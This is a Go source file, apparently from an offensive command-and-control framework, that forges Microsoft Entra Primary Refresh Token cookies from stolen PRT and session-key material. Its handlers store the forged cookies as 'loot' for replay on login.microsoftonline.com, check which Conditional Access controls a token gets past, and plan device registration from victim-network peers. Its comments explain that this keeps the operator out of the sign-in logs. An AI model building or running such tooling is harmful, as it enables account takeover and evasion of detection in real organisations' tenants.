package main

// ENTRA — the PRT chain, from the controller's side.
//
// WHAT RUNS WHERE, and the reason is not architectural tidiness:
//
//	THE CRYPTO IS HERE. Forging a PRT cookie is an offline HMAC over bytes the
//	operator already has, so it runs in the controller where it can be tested
//	against stated inputs (pkg/entra). No network, no host, no peer.
//
//	THE NETWORK IS NOT HERE, and must not be. Device registration, the PRT
//	request and Intune enrolment all talk to Microsoft, and Conditional Access
//	evaluates the SOURCE ADDRESS of those requests. A device registered from
//	the operator's own egress and then used from a victim network is a device
//	whose two halves disagree in the tenant's sign-in logs. Those steps belong
//	on a peer, and this file says so rather than offering a convenient button
//	that would get the operator caught.
//
// WHAT THIS GIVES AN OPERATOR TODAY. A PRT and its session key — from the
// aadprt BOF, from a DPAPI-decrypted CloudAP blob, from anywhere — turn into an
// `x-ms-RefreshTokenCredential` assertion, as many times and with whatever nonce
// as needed, and into an honest statement of which Conditional Access grants
// that assertion does and does not satisfy.

import (
	"encoding/base64"
	"encoding/hex"
	"encoding/json"
	"fmt"
	"io"
	"net/http"
	"strings"
	"time"

	"internal/sync-mesh/pkg/audit"
	"internal/sync-mesh/pkg/entra"
	"internal/sync-mesh/pkg/loot"
	"internal/sync-mesh/pkg/store"
)

// decodeSessionKey accepts the three shapes a session key actually arrives in,
// because the operator does not get to choose which one their source produced.
//
// IT REFUSES TO GUESS BETWEEN THEM when the input is ambiguous — 64 hex
// characters are also valid base64 — and says which it chose, because a key
// decoded the wrong way is 32 bytes of the wrong value and the only symptom is
// a cookie Entra rejects.
func decodeSessionKey(s string) ([]byte, string, error) {
	t := strings.TrimSpace(s)
	t = strings.ReplaceAll(t, " ", "")
	t = strings.ReplaceAll(t, "\n", "")

	// Hex first, and only when it is unambiguously hex: exactly 64 characters
	// from [0-9a-f]. That is what every tool that prints a session key emits.
	if len(t) == 64 && isHex(t) {
		b, err := hex.DecodeString(t)
		if err == nil {
			return b, "64 hex characters", nil
		}
	}
	if b, err := base64.StdEncoding.DecodeString(t); err == nil && len(b) == 32 {
		return b, "standard base64", nil
	}
	if b, err := base64.RawURLEncoding.DecodeString(strings.TrimRight(t, "=")); err == nil && len(b) == 32 {
		return b, "base64url", nil
	}
	// A length that is not 32 is the interesting failure, so it is named.
	if b, err := base64.StdEncoding.DecodeString(t); err == nil {
		return nil, "", errEntra("the session key decoded to %d bytes, not 32. "+
			"Entra issues a 256-bit key with the PRT; a longer value is usually the "+
			"ENCRYPTED key blob, which has to be decrypted with the device's "+
			"transport key first — that is the device's job and cannot be done here",
			len(b))
	}
	return nil, "", errEntra("the session key is neither 64 hex characters nor " +
		"base64 of 32 bytes, so it was not decoded at all. Guessing a third " +
		"encoding would produce 32 bytes of the wrong value, and the only symptom " +
		"would be a cookie Entra rejects")
}

func isHex(s string) bool {
	for _, c := range s {
		if !(c >= '0' && c <= '9' || c >= 'a' && c <= 'f' || c >= 'A' && c <= 'F') {
			return false
		}
	}
	return len(s) > 0
}

func errEntra(format string, a ...any) error {
	return fmt.Errorf(format, a...)
}

func registerEntraHandlers(mux *http.ServeMux) {
	// FORGE: a PRT + session key become an assertion. Offline, repeatable.
	mux.HandleFunc("/api/entra/prtcookie", func(w http.ResponseWriter, r *http.Request) {
		w.Header().Set("Content-Type", "application/json")
		enc := json.NewEncoder(w)
		if r.Method != http.MethodPost {
			enc.Encode(map[string]any{"error": "POST only"})
			return
		}
		var req struct {
			PRT        string `json:"prt"`
			SessionKey string `json:"session_key"`
			Nonce      string `json:"nonce"`
			Peer       string `json:"peer"`
			// Store asks for the result to be filed in Loot. Opt-in, because a
			// forged assertion is a credential and filing one the operator was
			// only inspecting would be a surprise.
			Store bool `json:"store"`
		}
		if err := json.NewDecoder(io.LimitReader(r.Body, 1<<20)).Decode(&req); err != nil {
			enc.Encode(map[string]any{"error": "invalid request body"})
			return
		}

		key, how, err := decodeSessionKey(req.SessionKey)
		if err != nil {
			enc.Encode(map[string]any{"error": err.Error()})
			return
		}
		cookie, err := entra.ForgePRTCookie(entra.CookieOptions{
			PRT: req.PRT, SessionKey: key, Nonce: req.Nonce,
		})
		if err != nil {
			enc.Encode(map[string]any{"error": err.Error()})
			return
		}

		out := map[string]any{
			"cookie":      cookie,
			"key_decoded": how,
			"header_name": "x-ms-RefreshTokenCredential",
			"honesty": []string{
				"THE SESSION KEY WAS READ AS " + strings.ToUpper(how) + ". A key " +
					"decoded the wrong way is 32 bytes of the wrong value, and the only " +
					"symptom is a cookie the service rejects — so which encoding was " +
					"used is reported rather than assumed.",
				"THIS ASSERTION IS FORGED, THE PRT IS NOT. The cookie is signed here " +
					"with a key derived from the session key, as often as you like. The " +
					"PRT itself was issued by Entra and cannot be produced locally.",
				"A NONCE MATTERS. Without request_nonce some endpoints accept the " +
					"cookie and the ones that matter do not. Fetch a nonce from the " +
					"tenant first and forge again — it costs nothing.",
			},
		}
		if req.Nonce == "" {
			out["warning"] = "no nonce was supplied, so the assertion carries no " +
				"request_nonce. That is a choice, not a default: fetch one and forge again."
		}

		if req.Store {
			filed, ferr := storeEntraCookie(cookie, req.Peer, req.Nonce != "")
			out["stored"] = filed
			if ferr != nil {
				out["store_error"] = ferr.Error()
			}
		}
		enc.Encode(out)
	})

	// ASSESS: what a token's claims and a device's state actually get past.
	mux.HandleFunc("/api/entra/assess", func(w http.ResponseWriter, r *http.Request) {
		w.Header().Set("Content-Type", "application/json")
		enc := json.NewEncoder(w)
		if r.Method != http.MethodPost {
			enc.Encode(map[string]any{"error": "POST only"})
			return
		}
		var req struct {
			Token        string `json:"token"`
			Registered   bool   `json:"registered"`
			Compliant    bool   `json:"compliant"`
			HybridJoined bool   `json:"hybrid_joined"`
			ManagedApp   bool   `json:"managed_app"`
		}
		if err := json.NewDecoder(io.LimitReader(r.Body, 1<<20)).Decode(&req); err != nil {
			enc.Encode(map[string]any{"error": "invalid request body"})
			return
		}

		var claims entra.Claims
		var parseErr string
		if strings.TrimSpace(req.Token) != "" {
			c, err := entra.ParseToken(req.Token)
			if err != nil {
				parseErr = err.Error()
			} else {
				claims = c
			}
		}
		a := entra.AssessConditionalAccess(claims, entra.DeviceState{
			Registered:   req.Registered,
			Compliant:    req.Compliant,
			HybridJoined: req.HybridJoined,
			ManagedApp:   req.ManagedApp,
		})
		res := map[string]any{"verdicts": a.Verdicts, "honesty": a.Honesty}
		if parseErr != "" {
			// NOT an error for the whole request: the device-state verdicts are
			// still valid without a token, and saying so beats refusing.
			res["token_note"] = parseErr + " — the device-based verdicts below do " +
				"not depend on a token and are unaffected."
		}
		if claims.UPN != "" || claims.DeviceID != "" {
			exp, left := claims.Expired(time.Now())
			res["claims"] = map[string]any{
				"upn": claims.UPN, "tenant": claims.TenantID,
				"device_id": claims.DeviceID, "amr": claims.AMR,
				"audience": claims.Audience, "expired": exp,
				"validity": left.Round(time.Second).String(),
			}
		}
		enc.Encode(res)
	})

	// THE NETWORK STEPS ARE NAMED AND REFUSED, with the reason.
	//
	// An endpoint that silently did not exist would read as a missing feature.
	// This says what the step is, why it has to run on a peer, and what it would
	// need — so the gap is a documented boundary rather than a hole.
	mux.HandleFunc("/api/entra/plan", func(w http.ResponseWriter, r *http.Request) {
		w.Header().Set("Content-Type", "application/json")
		json.NewEncoder(w).Encode(map[string]any{
			"implemented": []map[string]string{
				{"step": "forge a PRT cookie",
					"needs": "a PRT and its 32-byte session key",
					"where": "controller — offline HMAC, no network"},
				{"step": "assess Conditional Access",
					"needs": "a token's claims and the device's state",
					"where": "controller — pure analysis"},
				{"step": "loot a PRT cookie from a live session",
					"needs": "an Entra-joined host with a signed-in user",
					"where": "peer — the aadprt BOF (IProofOfPossessionCookieInfoManager)"},
			},
			"not_implemented": []map[string]string{
				{"step": "register a device in Entra",
					"needs": "credentials or a refresh token, and a generated device key",
					"where": "PEER. Conditional Access evaluates the source address, and " +
						"a device registered from the operator's egress then used from a " +
						"victim network disagrees with itself in the sign-in logs."},
				{"step": "request a PRT with a device certificate",
					"needs": "a registered device's cert + transport key, and credentials",
					"where": "PEER, same reason. This is the step that makes a PRT exist; " +
						"nothing local produces one."},
				{"step": "enrol the device in Intune (MDM)",
					"needs": "a registered device and a user with an Intune licence",
					"where": "PEER. And enrolling does NOT guarantee compliance: Intune " +
						"evaluates the tenant's policies — encryption, antivirus, patch " +
						"level — and a device reporting none of them is marked " +
						"non-compliant."},
				{"step": "enrich a PRT with an MFA claim",
					"needs": "an actual second factor, once",
					"where": "PEER + an interactive step. The amr claim cannot be added " +
						"locally, which is why roadtx prtenrich exists."},
			},
			"honesty": []string{
				"THE FOUR UNIMPLEMENTED STEPS ARE THE ONES THAT TOUCH MICROSOFT. They " +
					"are listed rather than stubbed, because a button that ran them from " +
					"the controller would put the operator's own address in the tenant's " +
					"sign-in log next to a device id they intend to use elsewhere.",
				"CREDIT: the chain is Dirk-jan Mollema's (ROADtools / roadtx), building " +
					"on his ROADtoken and Lee Christensen's RequestAADRefreshToken. What " +
					"is reimplemented here is the derivation and the claims analysis.",
			},
		})
	})
}

// storeEntraCookie files a forged assertion in Loot, with provenance that says
// it was forged rather than captured.
//
// THE DISTINCTION IS NOT COSMETIC. A captured cookie proves someone was signed
// in on that host; a forged one proves only that a PRT and key were held. A
// report that cannot tell them apart cannot say how the access was obtained.
func storeEntraCookie(cookie, peer string, withNonce bool) (bool, error) {
	s := getStore()
	if s == nil {
		return false, errEntra("no engagement is open, so there is nowhere to file it")
	}
	note := "FORGED here from a PRT + session key (not captured from a session). " +
		"Replay as the x-ms-RefreshTokenCredential cookie on login.microsoftonline.com."
	if !withNonce {
		note += " NO request_nonce: endpoints that require one will refuse it."
	}
	if err := s.AddFinding(store.Finding{
		Peer:      peer,
		Collector: "entra-prt-forge",
		Type:      string(loot.KindCookie),
		Preview:   "x-ms-RefreshTokenCredential",
		Detail:    note,
		Value:     cookie,
		Source:    "login.microsoftonline.com",
	}); err != nil {
		return false, err
	}
	if auditLog != nil {
		auditLog.Log(audit.EventCommandSent, peer,
			"entra: forged a PRT cookie and filed it in loot", "entra")
	}
	return true, nil
}
